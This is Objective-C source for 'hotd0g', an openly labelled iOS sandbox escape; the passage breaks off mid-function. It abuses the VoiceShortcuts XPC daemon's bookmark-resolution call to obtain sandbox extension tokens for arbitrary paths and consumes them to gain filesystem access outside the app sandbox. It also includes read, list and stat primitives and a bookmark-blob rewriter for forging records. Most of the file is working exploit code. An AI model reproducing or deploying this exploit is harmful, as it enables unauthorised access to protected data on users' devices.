//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "WalletBridge.h"
#import <FileProvider/FileProvider.h>
#import <ImageIO/ImageIO.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[hotd0g] %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"[hotd0g] %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

/// Drop the cached XPC connection/proxy. Called by interruption/invalidation
/// handlers and before a fresh scan; otherwise a dead connection is reused
/// forever and every retry fails with 4097.
static void DropConnection(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    gProxy = nil;
    gConn = nil;
    [lock unlock];
}

void hd_forget_connection(void) { DropConnection(); }

NSDictionary *hd_connect(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];
    // Already connected: hand back the live proxy instead of building a second
    // connection over the globals the first proxy still points at. Two concurrent
    // connects previously released gConn underneath an in-flight proxy and trapped.
    if (gProxy && gConn) {
        [lock unlock];
        L(@"hd_connect: reusing the live connection");
        return @{ @"ok": @YES, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"reused", @"shortcutCount": @(-1) };
    }
    LoadFrameworks();

    Class connCls = NSClassFromString(@"NSXPCConnection");
    if (!connCls) { [lock unlock]; return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" }; }
    gConn = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                  withObject:nil];
    if (!gConn) { [lock unlock]; return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" }; }

    // Build the interface from the daemon's REAL protocol so the wire signature
    // cannot be mine to get wrong; fall back to the local declaration only if the
    // framework did not load.
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    NSXPCInterface *iface = real
        ? [NSXPCInterface interfaceWithProtocol:real]
        : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    L(real ? @"interface built from REAL VCVoiceShortcutManagerXPCInterface"
           : @"WARNING: real protocol absent, using local declaration");
    [gConn setRemoteObjectInterface:iface];
    [gConn setInterruptionHandler:^{
        L(@"!! INTERRUPTED — dropping cached connection");
        DropConnection();
    }];
    [gConn setInvalidationHandler:^{
        L(@"!! INVALIDATED — dropping cached connection");
        DropConnection();
    }];
    [gConn resume];
    L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed");

    gProxy = [gConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        L(@"proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
    }];

    // Harness control first. If this does not reply, nothing below it means anything.
    __block NSNumber *count = nil;
    __block NSString *cerr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy getVoiceShortcutsWithCompletion:^(NSArray *shortcuts, NSError *error) {
        if (shortcuts) count = @(shortcuts.count);
        if (error) cerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    BOOL timedOut = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0;
    if (timedOut) {
        L(@"CONTROL getVoiceShortcuts -> NO REPLY within 8s");
        gProxy = nil;
        gConn = nil;
        [lock unlock];
        return @{ @"ok": @NO, @"protocolReal": @(real != nil),
                  @"control": @"no reply within 8s",
                  @"error": @"harness control did not reply" };
    }
    L(@"CONTROL getVoiceShortcuts -> count=%@ error=%@", count ?: @"nil", cerr ?: @"none");
    [lock unlock];
    return @{ @"ok": @YES, @"protocolReal": @(real != nil),
              @"control": count ? [NSString stringWithFormat:@"%@ shortcuts", count] : (cerr ?: @"replied"),
              @"shortcutCount": count ?: @(-1) };
}

NSDictionary *hd_grant(NSString *path) {
    if (!gProxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // bookmarkDataWithOptions: fails (NSCocoaError 260) for a path that cannot be
    // lstat'd, so such a path cannot be probed this way at all. errno=2 in the
    // pre-state means UNTESTED, not denied.
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> UNTESTED, bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@ — UNTESTED, not denied",
                             before[@"errnoValue"]] };
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            wrapperClass = NSStringFromClass([wo class]);
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
            }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        L(@"  resolveBookmarkData -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle > 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"tokenPreview": TokenPreview(scope),
              @"before": before,
              @"after": after };
}




NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
